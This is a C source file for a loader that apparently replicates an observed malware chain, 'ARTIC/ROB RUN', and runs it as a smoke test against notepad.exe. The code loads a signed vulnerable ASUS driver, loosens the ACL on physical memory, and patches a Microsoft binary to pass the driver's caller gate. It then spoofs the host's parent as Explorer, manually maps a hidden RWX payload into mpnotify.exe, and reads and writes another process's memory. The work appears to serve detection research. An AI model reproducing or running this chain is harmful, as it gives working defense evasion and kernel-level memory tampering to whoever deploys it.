/*
 * loader_main.c — ARTIC/ROB RUN replica orchestration.
 *
 * Chain (mirrors the observed ARTIC behavior):
 *   1. Deploy + load the signed AsIO2.sys through the manual-start
 *      "Asusgio2" service (same driver identity, same service).
 *   2. Start the target process if needed (default: notepad.exe for the
 *      benign smoke) and plant a marker buffer in it with regular APIs
 *      (validation ground truth only).
 *   3. Create the signed Microsoft host mpnotify.exe suspended with
 *      Explorer as reported parent (parent spoofing, best effort).
 *   4. Manually map the payload image into the host at 0x180000000:
 *      pathless, RWX, outside the PEB module list.
 *   5. Write the params block and start the payload thread (NtCreateThreadEx).
 *   6. Read the params block back, verify the engine results against the
 *      marker buffer, print PASS/FAIL markers, and clean up.
 */
#pragma comment(lib, "dbghelp.lib")
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <string.h>
#include <dbghelp.h>
#include "mapper.h"
#include "service_util.h"
#include "mpnotify_patch.h"
#include "rammap.h"
#include "ntkrnldata.h"
#include "probe.h"
#include "physmem_dacl.h"
#include "../common/params.h"

typedef LONG NTSTATUS;
typedef NTSTATUS (NTAPI *fn_NtCreateThreadEx)(PHANDLE, ACCESS_MASK, PVOID, HANDLE,
                                              PVOID, PVOID, ULONG, SIZE_T, SIZE_T,
                                              SIZE_T, PVOID);
typedef LONG (NTAPI *fn_NtQueryInformationProcess)(HANDLE, ULONG, PVOID, ULONG, PULONG);

typedef struct {
    LONG     ExitStatus;
    PVOID    PebBaseAddress;
    PVOID    AffinityMask;
    PVOID    BasePriority;
    ULONG_PTR UniqueProcessId;
    ULONG_PTR InheritedFromUniqueProcessId;
} PROCESS_BASIC_INFORMATION_MIN;

static void write_host_dump(HANDLE host, DWORD pid) {
    HANDLE f = CreateFileW(L"robrun-host.dmp", GENERIC_WRITE, 0, NULL,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f == INVALID_HANDLE_VALUE) {
        printf("[dump] cannot open dump file (err=%lu)\n", GetLastError());
        return;
    }
    BOOL ok = MiniDumpWriteDump(host, pid, f, MiniDumpWithFullMemory, NULL, NULL, NULL);
    if (ok) printf("[dump] robrun-host.dmp written\n");
    else    printf("[dump] MiniDumpWriteDump failed (err=%lu)\n", GetLastError());
    CloseHandle(f);
}

#define MARKER_SIZE 64

static DWORD find_pid_by_name(const wchar_t* name) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE)
        return 0;
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    DWORD pid = 0;
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, name) == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

static HANDLE open_host_with_explorer_parent(PROCESS_INFORMATION* pi,
                                             DWORD* host_pid_out) {
    wchar_t mpnotify[MAX_PATH];
    GetSystemDirectoryW(mpnotify, MAX_PATH);
    wcscat_s(mpnotify, MAX_PATH, L"\\mpnotify.exe");

    STARTUPINFOW si;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(pi, 0, sizeof(*pi));

    /* parent spoofing: Explorer, like the observed ARTIC hosts */
    HANDLE explorer = NULL;
    DWORD explorer_pid = find_pid_by_name(L"explorer.exe");
    if (explorer_pid) {
        explorer = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, explorer_pid);
    }
    DWORD flags = CREATE_SUSPENDED;
    STARTUPINFOEXW six;
    LPPROC_THREAD_ATTRIBUTE_LIST attr = NULL;
    if (explorer) {
        memset(&six, 0, sizeof(six));
        six.StartupInfo.cb = sizeof(six);
        six.StartupInfo.dwFlags = STARTF_USESHOWWINDOW;
        six.StartupInfo.wShowWindow = SW_HIDE;
        SIZE_T attr_size = 0;
        InitializeProcThreadAttributeList(NULL, 1, 0, &attr_size);
        attr = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attr_size);
        if (attr && InitializeProcThreadAttributeList(attr, 1, 0, &attr_size)) {
            if (UpdateProcThreadAttribute(attr, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                                          &explorer, sizeof(explorer), NULL, NULL)) {
                six.lpAttributeList = attr;
                flags |= EXTENDED_STARTUPINFO_PRESENT;
            }
        } else {
            HeapFree(GetProcessHeap(), 0, attr);
            attr = NULL;
        }
    } else {
        six.StartupInfo.cb = sizeof(six);
        six.StartupInfo.dwFlags = STARTF_USESHOWWINDOW;
        six.StartupInfo.wShowWindow = SW_HIDE;
    }

    wchar_t cmdline[MAX_PATH + 4];
    wcscpy_s(cmdline, MAX_PATH + 4, L"\"");
    wcscat_s(cmdline, MAX_PATH + 4, mpnotify);
    wcscat_s(cmdline, MAX_PATH + 4, L"\"");

    BOOL ok;
    if (attr && six.lpAttributeList) {
        ok = CreateProcessW(mpnotify, cmdline, NULL, NULL, FALSE, flags,
                            NULL, NULL, &six.StartupInfo, pi);
        printf("[host] CreateProcessW(mpnotify, parent=explorer) -> %s\n",
               ok ? "ok" : "failed");
    } else {
        ok = CreateProcessW(mpnotify, cmdline, NULL, NULL, FALSE, flags,
                            NULL, NULL, &six.StartupInfo, pi);
        printf("[host] CreateProcessW(mpnotify, parent=%s) -> %s\n",
               explorer ? "explorer" : "loader", ok ? "ok" : "failed");
    }
    if (attr) {
        DeleteProcThreadAttributeList(attr);
        HeapFree(GetProcessHeap(), 0, attr);
    }
    if (explorer) CloseHandle(explorer);
    if (!ok) {
        printf("[host] last error %lu\n", GetLastError());
        return NULL;
    }
    *host_pid_out = pi->dwProcessId;
    printf("[host] mpnotify.exe pid=%lu (suspended)\n", pi->dwProcessId);
    return pi->hProcess;
}

int wmain(int argc, wchar_t** argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    const wchar_t* target_name = L"notepad.exe";
    const wchar_t* payload_path = L"RR-EXT.exe";
    int do_write = 1;
    int keep = 0;
    for (int i = 1; i < argc; i++) {
        if (_wcsicmp(argv[i], L"--target") == 0 && i + 1 < argc)
            target_name = argv[++i];
        else if (_wcsicmp(argv[i], L"--payload") == 0 && i + 1 < argc)
            payload_path = argv[++i];
        else if (_wcsicmp(argv[i], L"--no-write") == 0)
            do_write = 0;
        else if (_wcsicmp(argv[i], L"--keep") == 0)
            keep = 1;
        else if (_wcsicmp(argv[i], L"--probe") == 0) {
            if (robrun_ensure_asio2() != 0) return 1;
            robrun_ensure_physmem_dacl();
            return run_probe();
        }
    }
    printf("ROBRUN_LOADER_START target=%ls\n", target_name);

    /* 1. driver + service */
    if (robrun_ensure_asio2() != 0) {
        printf("ROBRUN_DRIVER_FAIL=1\n");
        return 1;
    }
    printf("ROBRUN_DRIVER_OK=1\n");

    /* 1b. make \Device\PhysicalMemory openable (deny-all DACL on new builds) */
    if (robrun_ensure_physmem_dacl() != 0) {
        printf("ROBRUN_PHYSMEM_FAIL=1\n");
        return 1;
    }
    printf("ROBRUN_PHYSMEM_OK=1\n");

    /* 1b. make the host image pass AsIO2's caller gate (ASUSCERT resource) */
    if (robrun_ensure_mpnotify_asuscert() != 0) {
        printf("ROBRUN_HOSTPATCH_FAIL=1\n");
        return 1;
    }
    printf("ROBRUN_HOSTPATCH_OK=1\n");

    /* 2. target: reuse if running, else start notepad from System32 */
    DWORD target_pid = find_pid_by_name(target_name);
    int we_started_target = 0;
    if (!target_pid) {
        wchar_t path[MAX_PATH];
        GetSystemDirectoryW(path, MAX_PATH);
        wcscat_s(path, MAX_PATH, L"\\");
        wcscat_s(path, MAX_PATH, target_name);
        STARTUPINFOW si;
        PROCESS_INFORMATION pi;
        memset(&si, 0, sizeof(si));
        si.cb = sizeof(si);
        if (!CreateProcessW(path, NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
            printf("ROBRUN_TARGET_FAIL=1 (cannot start %ls, err=%lu)\n",
                   target_name, GetLastError());
            return 1;
        }
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        target_pid = pi.dwProcessId;
        we_started_target = 1;
        printf("[target] started %ls pid=%lu\n", target_name, target_pid);
        Sleep(1500);
        /* the System32 notepad.exe stub may hand off to the packaged app */
        DWORD relaunched = find_pid_by_name(target_name);
        if (relaunched && relaunched != target_pid) {
            printf("[target] stub handed off; using pid=%lu\n", relaunched);
            target_pid = relaunched;
        }
    } else {
        printf("[target] reusing running %ls pid=%lu\n", target_name, target_pid);
    }

    HANDLE target = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_READ |
                                PROCESS_VM_WRITE | PROCESS_QUERY_INFORMATION,
                                FALSE, target_pid);
    if (!target) {
        printf("ROBRUN_TARGET_FAIL=1 (OpenProcess err=%lu)\n", GetLastError());
        return 1;
    }

    /* marker buffer with pattern "ROBRUNSMOKE-<i>" */
    uint64_t marker_va = (uint64_t)VirtualAllocEx(target, NULL, MARKER_SIZE,
                                                  MEM_COMMIT | MEM_RESERVE,
                                                  PAGE_READWRITE);
    if (!marker_va) {
        printf("ROBRUN_TARGET_FAIL=1 (VirtualAllocEx err=%lu)\n", GetLastError());
        return 1;
    }
    uint8_t pattern[MARKER_SIZE];
    for (int i = 0; i < MARKER_SIZE; i++) pattern[i] = (uint8_t)('A' + (i % 26));
    SIZE_T w = 0;
    if (!WriteProcessMemory(target, (LPVOID)marker_va, pattern, MARKER_SIZE, &w) ||
        w != MARKER_SIZE) {
        printf("ROBRUN_TARGET_FAIL=1 (marker write err=%lu)\n", GetLastError());
        return 1;
    }
    printf("[target] marker planted at 0x%llX (%d bytes)\n",
           (unsigned long long)marker_va, MARKER_SIZE);

    /* 3. host */
    PROCESS_INFORMATION host_pi;
    DWORD host_pid = 0;
    HANDLE host = open_host_with_explorer_parent(&host_pi, &host_pid);
    if (!host) {
        printf("ROBRUN_HOST_FAIL=1\n");
        return 1;
    }

    /* 4. pathless manual map at 0x180000000 */
    robrun_mapped_image img;
    if (robrun_manual_map(host, payload_path, &img) != 0) {
        printf("ROBRUN_MAP_FAIL=1\n");
        return 1;
    }

    /* 5. params + thread */
    robrun_params prm;
    memset(&prm, 0, sizeof(prm));
    prm.magic = ROBRUN_PARAMS_MAGIC;
    prm.api_version = ROBRUN_PARAMS_VERSION;
    prm.flags = do_write ? ROBRUN_FLAG_WRITE_DEMO : 0;
    prm.host_pid = host_pid;
    prm.marker_va = marker_va;
    prm.marker_size = MARKER_SIZE;
    {
        LARGE_INTEGER t;
        QueryPerformanceCounter(&t);
        prm.write_tick = (uint64_t)t.QuadPart;
    }
    {
        uint64_t kb = 0;
        if (GetPhysicallyInstalledSystemMemory(&kb))
            prm.ram_upper = kb * 1024ull;
    }
    {
        uint64_t bases[64], sizes[64];
        int n = robrun_read_ram_ranges(bases, sizes, 64);
        if (n > 0) {
            uint64_t top = 0;
            prm.ram_range_count = (uint32_t)n;
            for (int k = 0; k < n; k++) {
                prm.ram_ranges[k].base = bases[k];
                prm.ram_ranges[k].size = sizes[k];
                if (bases[k] + sizes[k] > top) top = bases[k] + sizes[k];
            }
            if (top) prm.ram_upper = top;
            printf("[rammap] using %d firmware RAM ranges, top=0x%llX\n",
                   n, (unsigned long long)prm.ram_upper);
        }
    }
    {
        robrun_ntdata nt;
        if (robrun_resolve_ntdata(&nt) != 0) {
            printf("ROBRUN_NTDATA_FAIL=1\n");
            return 1;
        }
        prm.nt_base = nt.kernel_base;
        prm.psi_rva = nt.psi_rva;
    }
    {
        fn_NtQueryInformationProcess NtQueryInformationProcess =
            (fn_NtQueryInformationProcess)GetProcAddress(
                GetModuleHandleW(L"ntdll.dll"), "NtQueryInformationProcess");
        PROCESS_BASIC_INFORMATION_MIN pbi;
        memset(&pbi, 0, sizeof(pbi));
        if (NtQueryInformationProcess &&
            NtQueryInformationProcess(host, 0 /* ProcessBasicInformation */,
                                      &pbi, sizeof(pbi), NULL) == 0) {
            prm.host_peb = (uint64_t)pbi.PebBaseAddress;
            printf("[host] PEB at 0x%llX\n", (unsigned long long)prm.host_peb);
        }
    }
    wcscpy_s(prm.target_name, 60, target_name);

    if (robrun_write_params(host, &img, &prm) != 0) {
        printf("ROBRUN_MAP_FAIL=1\n");
        return 1;
    }

    fn_NtCreateThreadEx NtCreateThreadEx = (fn_NtCreateThreadEx)
        GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtCreateThreadEx");
    if (!NtCreateThreadEx) {
        printf("ROBRUN_MAP_FAIL=1 (no NtCreateThreadEx)\n");
        return 1;
    }
    HANDLE thread = NULL;
    NTSTATUS st = NtCreateThreadEx(&thread, THREAD_ALL_ACCESS, NULL, host,
                                   (LPVOID)(img.remote_base + img.entry_rva),
                                   NULL, 0, 0, 0, 0, NULL);
    if (st < 0) {
        printf("ROBRUN_MAP_FAIL=1 (NtCreateThreadEx 0x%lX)\n", (unsigned long)st);
        return 1;
    }
    printf("[host] payload thread started\n");

    /* 6. poll params; trace stage transitions (fast window first) */
    robrun_params out;
    int done = 0;
    uint32_t last_stage = 0xFFFFFFFF;
    uint32_t last_pairs = 0;
    for (int i = 0; i < 60000; i++) { /* ~1 s fast poll + up to ~13 min at 50 ms */
        SIZE_T r = 0;
        BOOL ok = ReadProcessMemory(host, (LPCVOID)(img.remote_base + img.params_rva),
                                    &out, sizeof(out), &r) && r == sizeof(out);
        if (ok) {
            if (out.out_status != last_stage) {
                printf("ROBRUN_STAGE=%lu pairs=%lu crc=%lX peb=%llX ldr=%llX first=%llX f0=%llX pat=",
                       out.out_status, out.out_ioctl_pairs,
                       out.out_read_crc,
                       (unsigned long long)out.out_self_cr3,
                       (unsigned long long)out.out_target_cr3,
                       (unsigned long long)out.out_target_eproc,
                       (unsigned long long)out.out_target_base);
                for (int k = 0; k < 40; k++) printf("%02x", out.out_pattern[k]);
                printf(" (iter %d)\n", i);
                last_stage = out.out_status;
            } else if (out.out_ioctl_pairs != last_pairs) {
                printf("ROBRUN_PROGRESS stage=%lu pairs=%lu (iter %d)\n",
                       out.out_status, out.out_ioctl_pairs, i);
                last_pairs = out.out_ioctl_pairs;
            }
            if (out.out_done) { done = 1; break; }
        } else {
            if (last_stage != 0xFFFFFFFE) {
                DWORD ec = 0;
                GetExitCodeProcess(host, &ec);
                printf("ROBRUN_PARAMS_UNREADABLE=1 last_stage=%lu host_exit=0x%08lX (iter %d)\n",
                       last_stage == 0xFFFFFFFF ? 0 : last_stage,
                       (unsigned long)ec, i);
                last_stage = 0xFFFFFFFE;
            }
        }
        if (i < 40000) Sleep(0); else Sleep(50);
    }
    (void)last_pairs;
    if (!done) {
        SIZE_T r = 0;
        if (ReadProcessMemory(host, (LPCVOID)(img.remote_base + img.params_rva),
                              &out, sizeof(out), &r) && r == sizeof(out)) {
            printf("ROBRUN_LAST_STAGE=%lu\n", out.out_status);
            printf("ROBRUN_LAST_IOCTL_PAIRS=%lu\n", out.out_ioctl_pairs);
        }
        write_host_dump(host, host_pid);
        printf("ROBRUN_TIMEOUT=1\n");
        return 1;
    }
    printf("ROBRUN_STATUS=%lu\n", out.out_status);
    printf("ROBRUN_SELF_CR3=0x%llX\n", (unsigned long long)out.out_self_cr3);
    printf("ROBRUN_TARGET_CR3=0x%llX\n", (unsigned long long)out.out_target_cr3);
    printf("ROBRUN_TARGET_EPROC=0x%llX\n", (unsigned long long)out.out_target_eproc);
    printf("ROBRUN_TARGET_BASE=0x%llX\n", (unsigned long long)out.out_target_base);
    printf("ROBRUN_IDENTITY_VA=0x%llX\n", (unsigned long long)out.out_identity_va);
    printf("ROBRUN_IOCTL_PAIRS=%lu\n", out.out_ioctl_pairs);
    printf("ROBRUN_READ_CRC=0x%08lX\n", out.out_read_crc);

    int read_ok = memcmp(out.out_pattern, pattern, MARKER_SIZE) == 0;
    printf("ROBRUN_READ_VERIFIED=%d\n", read_ok ? 1 : 0);

    int write_ok = 0;
    if (do_write && out.out_status == ROBRUN_STATUS_OK) {
        uint8_t final_buf[MARKER_SIZE];
        SIZE_T r = 0;
        if (ReadProcessMemory(target, (LPCVOID)marker_va, final_buf,
                              MARKER_SIZE, &r) && r == MARKER_SIZE) {
            int ok = 1;
            for (int i = 0; i < MARKER_SIZE; i += 8) {
                uint64_t v;
                memcpy(&v, final_buf + i, 8);
                if (v != prm.write_tick) { ok = 0; break; }
            }
            write_ok = ok;
        }
        printf("ROBRUN_WRITE_VERIFIED=%d\n", write_ok);
    }

    int success = (out.out_status == ROBRUN_STATUS_OK) && read_ok &&
                  (!do_write || write_ok);
    printf("ROBRUN_SMOKE_VERIFIED=%d\n", success ? 1 : 0);

    if (!keep) {
        TerminateProcess(host, 0);
        if (we_started_target) {
            TerminateProcess(target, 0);
        }
        printf("[cleanup] host%s terminated\n", we_started_target ? " and target" : "");
    } else {
        printf("[keep] host pid=%lu left running\n", host_pid);
    }

    robrun_unload_local(&img);
    CloseHandle(thread);
    CloseHandle(host);
    CloseHandle(target);
    CloseHandle(host_pi.hThread);
    return success ? 0 : 1;
}
